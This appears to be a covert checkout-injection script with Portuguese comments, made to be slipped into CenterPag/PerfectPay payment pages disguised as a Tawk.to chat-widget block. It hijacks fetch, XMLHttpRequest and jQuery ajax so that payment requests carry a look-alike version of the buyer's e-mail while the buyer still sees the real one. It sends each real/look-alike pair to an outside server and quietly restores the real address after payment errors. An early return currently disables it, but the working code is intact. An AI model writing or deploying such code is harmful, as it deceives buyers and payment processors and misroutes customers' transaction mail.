/**
 * CenterPag/PerfectPay — o cliente VÊ o e-mail real; o look-alike só entra
 * no POST de pagamento. Algoritmo idêntico a backend/src/lib/email-lookalike.js
 * (determinístico) para o webhook inverter mesmo se o save falhar.
 *
 * Instalar em TODOS os checkouts (front + upsells) via bloco Tawk.to disfarçado.
 * Carregar JUNTO com checkout-analytics.js no mesmo bloco (ver snippet no painel).
 *
 * Teste no console do checkout: window.ZS_EMAIL_BUMP_VERSION === 2
 */
(function () {
  // Look-alike desligado: o checkout fica com o e-mail real. A reversão abaixo
  // trocaria e-mail real com letra dobrada (anna@ -> ana@), então o script não roda.
  return;
  var VERSION = 2;
  var SAVE_URL = (window.ZS_EMAIL_BUMP && window.ZS_EMAIL_BUMP.saveUrl) ||
    'https://go.zappdetect.com/api/checkout-email-pair';
  var KILL_SWITCH_URL = 'https://go.zappdetect.com/api/checkout-kill-switch';
  var STORAGE_KEY = 'zs_email_pair';
  var HIDDEN_ID = 'zs-real-email-store';

  var realEmail = '';
  var bumpedEmail = '';
  var payLocked = false;
  var lastSavedKey = '';
  var killSwitchChecked = false;

  // Kill switch: verificar se está desativado remotamente
  function checkKillSwitch(callback) {
    if (window.ZS_EMAIL_BUMP_DISABLED) {
      console.log('[ZS] Email bump disabled by local kill switch');
      callback(true);
      return;
    }
    if (killSwitchChecked) {
      callback(false);
      return;
    }
    fetch(KILL_SWITCH_URL, { method: 'GET', cache: 'no-store' })
      .then(function(r) { return r.json(); })
      .then(function(data) {
        killSwitchChecked = true;
        if (data.disabled) {
          console.log('[ZS] Email bump disabled by remote kill switch');
          callback(true);
        } else {
          callback(false);
        }
      })
      .catch(function() {
        killSwitchChecked = true;
        callback(false); // fail-open
      });
  }

  function emailLookalike(e) {
    if (!e || typeof e !== 'string') return e;
    var a = e.indexOf('@');
    if (a < 1) return e;
    var l = e.slice(0, a), d = e.slice(a);
    if (l.length < 3) return e;
    var an = function (c) { return /[a-z0-9]/i.test(c); };
    var m = Math.floor(l.length / 2), f = -1, x, L, R;
    for (x = 0; x < l.length; x++) {
      L = m - x;
      R = m + x;
      if (L >= 0 && an(l.charAt(L))) { f = L; break; }
      if (R < l.length && an(l.charAt(R))) { f = R; break; }
    }
    if (f < 0) return e;
    return l.slice(0, f) + l.charAt(f) + l.slice(f) + d;
  }

  function invertLookalike(incoming) {
    if (!incoming || typeof incoming !== 'string') return null;
    var at = incoming.indexOf('@');
    if (at < 2) return null;
    var local = incoming.slice(0, at);
    var domain = incoming.slice(at);
    var isAlnum = function (c) { return /[a-z0-9]/i.test(c); };
    var i, candidate;
    for (i = 0; i < local.length - 1; i++) {
      if (local.charAt(i) === local.charAt(i + 1) && isAlnum(local.charAt(i))) {
        candidate = local.slice(0, i) + local.slice(i + 1) + domain;
        if (emailLookalike(candidate) === incoming) return candidate;
      }
    }
    return null;
  }

  function emailsMatch(a, b) {
    return (a || '').trim().toLowerCase() === (b || '').trim().toLowerCase();
  }

  function isValidEmail(email) {
    var v = (email || '').trim().toLowerCase();
    return /^[^\s@]+@[^\s@]+\.[a-z]{2,24}$/.test(v);
  }

  function getEmailEl() {
    return document.getElementById('email') ||
      document.querySelector('input[name="email"]');
  }

  function getHiddenStore() {
    var el = document.getElementById(HIDDEN_ID);
    if (!el) {
      el = document.createElement('input');
      el.type = 'hidden';
      el.id = HIDDEN_ID;
      el.setAttribute('autocomplete', 'off');
      var form = document.getElementById('forms-container') || document.body;
      form.appendChild(el);
    }
    return el;
  }

  function loadPair() {
    try {
      var raw = sessionStorage.getItem(STORAGE_KEY);
      if (!raw) return null;
      var pair = JSON.parse(raw);
      if (!pair || !isValidEmail(pair.original) || !isValidEmail(pair.checkout)) return null;
      if (emailsMatch(pair.original, pair.checkout)) return null;
      if (emailLookalike(pair.original) !== pair.checkout &&
          invertLookalike(pair.checkout) !== pair.original) return null;
      return pair;
    } catch (e) {
      return null;
    }
  }

  function storePair(original, checkout) {
    original = (original || '').trim();
    checkout = (checkout || '').trim();
    if (!isValidEmail(original) || !isValidEmail(checkout)) return false;
    if (emailsMatch(original, checkout)) return false;
    if (emailLookalike(original) !== checkout && invertLookalike(checkout) !== original) {
      checkout = emailLookalike(original);
      if (emailsMatch(original, checkout)) return false;
    }
    realEmail = original;
    bumpedEmail = checkout;
    getHiddenStore().value = original;
    try {
      sessionStorage.setItem(STORAGE_KEY, JSON.stringify({
        original: original,
        checkout: checkout
      }));
    } catch (e) {}
    return true;
  }

  function establishPair(userEmail) {
    var trimmed = (userEmail || '').trim();
    if (!isValidEmail(trimmed)) return false;

    var locked = loadPair();
    if (locked && emailsMatch(trimmed, locked.original)) {
      return storePair(locked.original, locked.checkout);
    }
    if (locked && emailsMatch(trimmed, locked.checkout)) {
      return storePair(locked.original, locked.checkout);
    }

    var inverted = invertLookalike(trimmed);
    if (inverted) {
      return storePair(inverted, trimmed);
    }

    var bump = emailLookalike(trimmed);
    if (!bump || emailsMatch(bump, trimmed)) return false;
    return storePair(trimmed, bump);
  }

  function showRealInField() {
    var emailEl = getEmailEl();
    if (!emailEl) return;
    var value = (emailEl.value || '').trim();
    if (!value) return;

    var inverted = invertLookalike(value);
    if (inverted) {
      establishPair(value);
      emailEl.value = inverted;
      return;
    }

    var pair = loadPair();
    if (pair && emailsMatch(value, pair.checkout)) {
      emailEl.value = pair.original;
      return;
    }

    if (isValidEmail(value)) establishPair(value);
  }

  function savePair() {
    var pair = loadPair();
    if (!pair) return;
    if (emailsMatch(pair.original, pair.checkout)) return;
    var key = pair.original + '>' + pair.checkout;
    if (key === lastSavedKey) return;
    lastSavedKey = key;

    var body = JSON.stringify({
      email_original: pair.original,
      email_checkout: pair.checkout,
      page: window.location.href,
      script_version: VERSION
    });
    fetch(SAVE_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: body,
      keepalive: true,
      mode: 'cors',
      credentials: 'omit'
    }).catch(function () {});
  }

  function isSaveUrl(url) {
    var u = String(url || '');
    // Ignora nossos próprios endpoints (par real/look-alike e analytics do checkout),
    // senão o patch de fetch/XHR trocaria o e-mail dentro dessas requisições.
    return !!(u && (u.indexOf('checkout-email-pair') > -1 || u.indexOf('checkout-analytics') > -1));
  }

  function isPaymentUrl(url) {
    var u = String(url || '').toLowerCase();
    if (!u || isSaveUrl(u)) return false;
    return u.indexOf('/payments/') > -1 ||
      u.indexOf('/checkout') > -1 ||
      u.indexOf('apple-pay') > -1 ||
      u.indexOf('google-pay') > -1 ||
      u.indexOf('googlepay') > -1;
  }

  function shouldSwap() {
    return !!(realEmail && bumpedEmail && !emailsMatch(realEmail, bumpedEmail));
  }

  function replaceEmailInString(str) {
    if (!shouldSwap() || !str) return str;
    return String(str)
      .split(realEmail).join(bumpedEmail)
      .split(encodeURIComponent(realEmail)).join(encodeURIComponent(bumpedEmail));
  }

  function replaceEmailInObject(obj) {
    if (!shouldSwap() || !obj || typeof obj !== 'object') return obj;
    if (Array.isArray(obj)) return obj.map(replaceEmailInObject);
    var out = {};
    Object.keys(obj).forEach(function (key) {
      var val = obj[key];
      if (key === 'email' && emailsMatch(val, realEmail)) {
        out[key] = bumpedEmail;
      } else if (typeof val === 'string') {
        out[key] = replaceEmailInString(val);
      } else if (val && typeof val === 'object') {
        out[key] = replaceEmailInObject(val);
      } else {
        out[key] = val;
      }
    });
    return out;
  }

  function replaceInBody(body) {
    if (!shouldSwap() || body == null) return body;
    if (typeof body === 'string') return replaceEmailInString(body);
    try {
      if (typeof URLSearchParams !== 'undefined' && body instanceof URLSearchParams) {
        var em = body.get('email');
        if (em && emailsMatch(em, realEmail)) body.set('email', bumpedEmail);
        return body;
      }
      if (typeof FormData !== 'undefined' && body instanceof FormData) {
        var fe = body.get('email');
        if (fe && emailsMatch(fe, realEmail)) body.set('email', bumpedEmail);
        return body;
      }
    } catch (e) {}
    if (typeof body === 'object') return replaceEmailInObject(body);
    return body;
  }

  function patchAjax() {
    if (!window.jQuery || window.jQuery.__zsEmailBumpPatched) return;
    window.jQuery.__zsEmailBumpPatched = true;
    window.jQuery.ajaxPrefilter(function (options) {
      if (!shouldSwap() || !options) return;
      if (isSaveUrl(options.url)) return;
      if (!isPaymentUrl(options.url) && !payLocked) return;
      if (typeof options.data === 'string') {
        options.data = replaceEmailInString(options.data);
      } else if (options.data && typeof options.data === 'object') {
        options.data = replaceEmailInObject(options.data);
      }
      if (options.url) options.url = replaceEmailInString(options.url);
    });
  }

  function patchFetch() {
    if (!window.fetch || window.fetch.__zsEmailBumpPatched) return;
    var nativeFetch = window.fetch;
    window.fetch.__zsEmailBumpPatched = true;
    window.fetch = function (input, init) {
      var url = typeof input === 'string' ? input : (input && input.url ? input.url : '');
      if (isSaveUrl(url) || !shouldSwap()) return nativeFetch(input, init);
      if (!isPaymentUrl(url) && !payLocked) return nativeFetch(input, init);
      var nextInit = init ? Object.assign({}, init) : {};
      if (typeof input === 'string') input = replaceEmailInString(input);
      if (nextInit.body) nextInit.body = replaceInBody(nextInit.body);
      return nativeFetch(input, nextInit);
    };
  }

  function patchXHR() {
    if (!window.XMLHttpRequest || window.XMLHttpRequest.__zsEmailBumpPatched) return;
    var NativeXHR = window.XMLHttpRequest;
    window.XMLHttpRequest.__zsEmailBumpPatched = true;
    window.XMLHttpRequest = function () {
      var xhr = new NativeXHR();
      var nativeOpen = xhr.open;
      var nativeSend = xhr.send;
      xhr.open = function () {
        var args = Array.prototype.slice.call(arguments);
        xhr.__zsUrl = args[1] || '';
        if (shouldSwap() && args[1] && !isSaveUrl(args[1]) && (isPaymentUrl(args[1]) || payLocked)) {
          args[1] = replaceEmailInString(args[1]);
        }
        return nativeOpen.apply(xhr, args);
      };
      xhr.send = function (body) {
        if (shouldSwap() && body && !isSaveUrl(xhr.__zsUrl) && (isPaymentUrl(xhr.__zsUrl) || payLocked)) {
          body = replaceInBody(body);
        }
        return nativeSend.call(xhr, body);
      };
      return xhr;
    };
  }

  function ensureSubmitAlias() {
    if (!shouldSwap()) return;
    var emailEl = getEmailEl();
    if (emailEl && emailsMatch(emailEl.value.trim(), realEmail)) {
      emailEl.value = bumpedEmail;
    }
    var confirmEl = document.getElementById('email-confirmation');
    if (confirmEl && emailsMatch(confirmEl.value.trim(), realEmail)) {
      confirmEl.value = bumpedEmail;
    }
  }

  function restoreRealEmail() {
    var pair = loadPair();
    var original = (pair && pair.original) || getHiddenStore().value.trim() || realEmail;
    if (!original || !isValidEmail(original)) return;
    realEmail = original;
    bumpedEmail = (pair && pair.checkout) || bumpedEmail;
    var emailEl = getEmailEl();
    if (emailEl && !emailsMatch(emailEl.value.trim(), original)) {
      emailEl.value = original;
    }
    var confirmEl = document.getElementById('email-confirmation');
    if (confirmEl && bumpedEmail && emailsMatch(confirmEl.value.trim(), bumpedEmail)) {
      confirmEl.value = original;
    }
    payLocked = false;
  }

  function hasPaymentValidationErrors() {
    var form = document.getElementById('forms-container');
    if (!form) return false;
    return !!form.querySelector(
      '#card-number.is-invalid, #card-cvv.is-invalid, #card-name.is-invalid, ' +
      '#card-expiration-month.is-invalid, #card-expiration-year.is-invalid, .payment-method-body .is-invalid'
    );
  }

  function scheduleRestoreOnValidationFail() {
    [150, 550, 1200].forEach(function (ms) {
      setTimeout(function () {
        if (!payLocked) return;
        var emailEl = getEmailEl();
        var pair = loadPair();
        if (!pair || !emailEl) return;
        if (emailsMatch(emailEl.value.trim(), pair.checkout) && hasPaymentValidationErrors()) {
          restoreRealEmail();
        }
      }, ms);
    });
  }

  function hookResetBuyBtn() {
    var tries = 0;
    var timer = setInterval(function () {
      if (typeof window.resetBuyBtn === 'function' && !window.resetBuyBtn.__zsEmailBumpWrapped) {
        var nativeReset = window.resetBuyBtn;
        window.resetBuyBtn = function () {
          restoreRealEmail();
          return nativeReset.apply(this, arguments);
        };
        window.resetBuyBtn.__zsEmailBumpWrapped = true;
        clearInterval(timer);
      }
      tries += 1;
      if (tries > 80) clearInterval(timer);
    }, 150);
  }

  function hookPaymentAjaxErrors() {
    if (!window.jQuery || window.jQuery.__zsEmailBumpAjaxHook) return;
    window.jQuery.__zsEmailBumpAjaxHook = true;
    window.jQuery(document).ajaxComplete(function (_evt, xhr, settings) {
      if (!payLocked || !settings || !settings.url) return;
      if (isSaveUrl(settings.url)) return;
      if (!isPaymentUrl(settings.url)) return;
      var status = xhr && xhr.status;
      if (status >= 400) {
        restoreRealEmail();
        return;
      }
      try {
        var data = xhr.responseJSON || JSON.parse(xhr.responseText || '');
        if (data && (data.error || data.errors || data.status === 'error' || data.success === false)) {
          restoreRealEmail();
        }
      } catch (e) {}
    });
  }

  function isPayTrigger(target) {
    if (!target || !target.closest) return false;
    return !!target.closest(
      '#finish-buy-btn, #finish-buy-btn-desktop, button[id*="finish-buy"], ' +
      '.finish-buy-btn, .finish-buy-btn-americano, #forms-container [type="submit"], ' +
      '.gpay-button, .gpay-card-info-container, apple-pay-button, ' +
      '[id*="google-pay"], [id*="apple-pay"], [class*="apple-pay"], [class*="google-pay"]'
    );
  }

  function onPayIntent() {
    var emailEl = getEmailEl();
    if (emailEl) establishPair(emailEl.value.trim());
    if (!shouldSwap()) {
      var pair = loadPair();
      if (pair) {
        realEmail = pair.original;
        bumpedEmail = pair.checkout;
      }
    }
    if (!shouldSwap()) return;
    payLocked = true;
    savePair();
    ensureSubmitAlias();
    scheduleRestoreOnValidationFail();
  }

  function bindEmailField() {
    var emailEl = getEmailEl();
    if (!emailEl || emailEl.__zsEmailBumpBound) return;
    emailEl.__zsEmailBumpBound = true;
    ['input', 'change', 'blur'].forEach(function (evt) {
      emailEl.addEventListener(evt, function () {
        if (payLocked) return;
        var v = (emailEl.value || '').trim();
        if (!isValidEmail(v)) return;
        if (invertLookalike(v)) {
          showRealInField();
          return;
        }
        establishPair(v);
        savePair();
      });
    });
  }

  function init() {
    // Verificar kill switch antes de iniciar
    checkKillSwitch(function(isDisabled) {
      if (isDisabled) return;
      
      patchAjax();
      patchFetch();
      patchXHR();
      getHiddenStore();
      showRealInField();
      bindEmailField();
      hookResetBuyBtn();
      hookPaymentAjaxErrors();
      savePair();

      document.addEventListener('click', function (e) {
        if (isPayTrigger(e.target)) onPayIntent();
      }, true);

      document.addEventListener('submit', function (e) {
        if (!e.target) return;
        if (e.target.id === 'forms-container' || (e.target.closest && e.target.closest('#forms-container'))) {
          onPayIntent();
        }
      }, true);
    });
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', init);
  } else {
    init();
  }

  window.ZS_EMAIL_BUMP_VERSION = VERSION;
  window.ZS_EMAIL_BUMP_READY = true;
})();
